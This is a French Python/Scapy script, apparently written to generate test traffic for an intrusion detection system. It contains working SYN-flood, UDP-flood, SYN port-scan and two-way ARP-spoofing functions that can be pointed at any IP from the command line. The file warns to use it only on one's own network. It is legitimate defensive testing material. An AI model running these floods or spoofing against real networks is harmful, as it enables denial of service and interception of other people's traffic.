"""
Script de simulation d'attaques pour tester l'IDPS
ATTENTION: À utiliser uniquement sur votre propre réseau !
"""

from scapy.all import *
import time
import sys
import argparse

def syn_flood_attack(target_ip, target_port=80, count=150):
    """
    Simule une attaque SYN Flood
    
    Args:
        target_ip: IP cible
        target_port: Port cible
        count: Nombre de paquets SYN à envoyer
    """
    print(f"\n[SYN FLOOD] Envoi de {count} paquets SYN vers {target_ip}:{target_port}")
    
    for i in range(count):
        # Créer un paquet SYN avec port source aléatoire
        src_port = RandShort()
        ip = IP(dst=target_ip)
        tcp = TCP(sport=src_port, dport=target_port, flags='S')
        packet = ip/tcp
        
        # Envoyer le paquet
        send(packet, verbose=0)
        
        if (i + 1) % 50 == 0:
            print(f"  Envoyé: {i + 1}/{count} paquets")
        
        time.sleep(0.01)  # Petit délai pour ne pas saturer
    
    print(f"✓ SYN Flood terminé: {count} paquets envoyés")


def port_scan_attack(target_ip, start_port=1, end_port=100):
    """
    Simule un scan de ports
    
    Args:
        target_ip: IP cible
        start_port: Port de début
        end_port: Port de fin
    """
    print(f"\n[PORT SCAN] Scan des ports {start_port}-{end_port} sur {target_ip}")
    
    open_ports = []
    
    for port in range(start_port, end_port + 1):
        # Créer un paquet SYN
        ip = IP(dst=target_ip)
        tcp = TCP(sport=RandShort(), dport=port, flags='S')
        packet = ip/tcp
        
        # Envoyer et attendre réponse
        response = sr1(packet, timeout=0.1, verbose=0)
        
        if response:
            if response.haslayer(TCP):
                if response[TCP].flags == 'SA':  # SYN-ACK = port ouvert
                    open_ports.append(port)
                    print(f"  Port {port}: OUVERT")
                    # Envoyer RST pour fermer la connexion
                    rst = IP(dst=target_ip)/TCP(sport=response[TCP].dport, dport=port, flags='R')
                    send(rst, verbose=0)
        
        if (port - start_port + 1) % 20 == 0:
            print(f"  Scanné: {port - start_port + 1}/{end_port - start_port + 1} ports")
    
    print(f"✓ Port Scan terminé: {len(open_ports)} ports ouverts trouvés")
    if open_ports:
        print(f"  Ports ouverts: {open_ports}")


def udp_flood_attack(target_ip, target_port=53, count=250):
    """
    Simule une attaque UDP Flood
    
    Args:
        target_ip: IP cible
        target_port: Port cible (53 = DNS)
        count: Nombre de paquets UDP
    """
    print(f"\n[UDP FLOOD] Envoi de {count} paquets UDP vers {target_ip}:{target_port}")
    
    for i in range(count):
        # Créer un paquet UDP avec données aléatoires
        ip = IP(dst=target_ip)
        udp = UDP(sport=RandShort(), dport=target_port)
        payload = Raw(load=RandString(size=100))
        packet = ip/udp/payload
        
        # Envoyer le paquet
        send(packet, verbose=0)
        
        if (i + 1) % 50 == 0:
            print(f"  Envoyé: {i + 1}/{count} paquets")
        
        time.sleep(0.01)
    
    print(f"✓ UDP Flood terminé: {count} paquets envoyés")


def arp_spoof_attack(target_ip, gateway_ip, count=50):
    """
    Simule une attaque ARP Spoofing
    
    Args:
        target_ip: IP de la victime
        gateway_ip: IP de la passerelle
        count: Nombre de paquets ARP
    """
    print(f"\n[ARP SPOOF] Envoi de {count} paquets ARP entre {target_ip} et {gateway_ip}")
    
    # Obtenir les MAC addresses
    try:
        target_mac = getmacbyip(target_ip)
        gateway_mac = getmacbyip(gateway_ip)
    except:
        print("  ⚠ Impossible d'obtenir les adresses MAC")
        print("  Utilisation de MAC factices pour la simulation")
        target_mac = "00:11:22:33:44:55"
        gateway_mac = "AA:BB:CC:DD:EE:FF"
    
    for i in range(count):
        # Envoyer un paquet ARP à la cible (prétendre être la passerelle)
        arp_to_target = ARP(
            op=2,  # is-at (réponse)
            pdst=target_ip,
            hwdst=target_mac,
            psrc=gateway_ip
        )
        send(arp_to_target, verbose=0)
        
        # Envoyer un paquet ARP à la passerelle (prétendre être la cible)
        arp_to_gateway = ARP(
            op=2,
            pdst=gateway_ip,
            hwdst=gateway_mac,
            psrc=target_ip
        )
        send(arp_to_gateway, verbose=0)
        
        if (i + 1) % 10 == 0:
            print(f"  Envoyé: {i + 1}/{count} paquets ARP")
        
        time.sleep(0.1)
    
    print(f"✓ ARP Spoof terminé: {count} paquets envoyés")


def mixed_attack_scenario(target_ip):
    """
    Scénario d'attaque mixte pour tester tous les types de détection
    
    Args:
        target_ip: IP cible
    """
    print("\n" + "="*70)
    print(" "*20 + "SCÉNARIO D'ATTAQUE MIXTE")
    print("="*70)
    print(f"\nCible: {target_ip}")
    print("\nCe scénario va simuler plusieurs types d'attaques:")
    print("  1. Port Scan (30 ports)")
    print("  2. SYN Flood (120 paquets)")
    print("  3. UDP Flood (220 paquets)")
    print("  4. ARP Spoof (30 paquets)")
    print("\n⚠ ATTENTION: Assurez-vous que l'IDPS est en cours d'exécution !")
    
    input("\nAppuyez sur ENTRÉE pour commencer...")
    
    # 1. Port Scan
    print("\n--- Étape 1/4 ---")
    port_scan_attack(target_ip, start_port=1, end_port=30)
    time.sleep(2)
    
    # 2. SYN Flood
    print("\n--- Étape 2/4 ---")
    syn_flood_attack(target_ip, count=120)
    time.sleep(2)
    
    # 3. UDP Flood
    print("\n--- Étape 3/4 ---")
    udp_flood_attack(target_ip, count=220)
    time.sleep(2)
    
    # 4. ARP Spoof (nécessite une IP de passerelle)
    print("\n--- Étape 4/4 ---")
    gateway_ip = input("Entrez l'IP de votre passerelle (ex: 192.168.1.1) ou ENTRÉE pour ignorer: ")
    if gateway_ip:
        arp_spoof_attack(target_ip, gateway_ip, count=30)
    else:
        print("  ARP Spoof ignoré")
    
    print("\n" + "="*70)
    print(" "*25 + "SCÉNARIO TERMINÉ")
    print("="*70)
    print("\n✓ Vérifiez l'interface IDPS pour voir les détections !")


def main():
    """
    Fonction principale
    """
    parser = argparse.ArgumentParser(
        description="Simulateur d'attaques pour tester l'IDPS",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Exemples d'utilisation:
  
  # Scénario complet (recommandé)
  python test_attacks.py --scenario 192.168.1.10
  
  # SYN Flood uniquement
  python test_attacks.py --syn-flood 192.168.1.10
  
  # Port Scan uniquement
  python test_attacks.py --port-scan 192.168.1.10
  
  # UDP Flood uniquement
  python test_attacks.py --udp-flood 192.168.1.10
  
  # ARP Spoof
  python test_attacks.py --arp-spoof 192.168.1.10 --gateway 192.168.1.1

⚠ IMPORTANT: Utilisez uniquement sur votre propre réseau !
        """
    )
    
    parser.add_argument('--scenario', metavar='TARGET_IP', 
                       help='Exécuter un scénario d\'attaque complet')
    parser.add_argument('--syn-flood', metavar='TARGET_IP',
                       help='Simuler une attaque SYN Flood')
    parser.add_argument('--port-scan', metavar='TARGET_IP',
                       help='Simuler un scan de ports')
    parser.add_argument('--udp-flood', metavar='TARGET_IP',
                       help='Simuler une attaque UDP Flood')
    parser.add_argument('--arp-spoof', metavar='TARGET_IP',
                       help='Simuler une attaque ARP Spoofing')
    parser.add_argument('--gateway', metavar='GATEWAY_IP',
                       help='IP de la passerelle (pour ARP Spoof)')
    parser.add_argument('--count', type=int, default=None,
                       help='Nombre de paquets (optionnel)')
    
    args = parser.parse_args()
    
    # Vérifier les privilèges
    if os.geteuid() != 0 if hasattr(os, 'geteuid') else True:
        print("⚠ ATTENTION: Ce script nécessite des privilèges administrateur")
        print("  Windows: Exécutez PowerShell en tant qu'administrateur")
        print("  Linux: Utilisez sudo\n")
    
    # Exécuter l'attaque demandée
    if args.scenario:
        mixed_attack_scenario(args.scenario)
    
    elif args.syn_flood:
        count = args.count if args.count else 150
        syn_flood_attack(args.syn_flood, count=count)
    
    elif args.port_scan:
        end_port = args.count if args.count else 100
        port_scan_attack(args.port_scan, end_port=end_port)
    
    elif args.udp_flood:
        count = args.count if args.count else 250
        udp_flood_attack(args.udp_flood, count=count)
    
    elif args.arp_spoof:
        if not args.gateway:
            print("❌ Erreur: --gateway requis pour ARP Spoof")
            sys.exit(1)
        count = args.count if args.count else 50
        arp_spoof_attack(args.arp_spoof, args.gateway, count=count)
    
    else:
        parser.print_help()
        print("\n💡 Astuce: Utilisez --scenario pour un test complet !")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n⚠ Attaque interrompue par l'utilisateur")
        sys.exit(0)
    except Exception as e:
        print(f"\n❌ Erreur: {e}")
        import traceback
        traceback.print_exc()
        sys.exit(1)
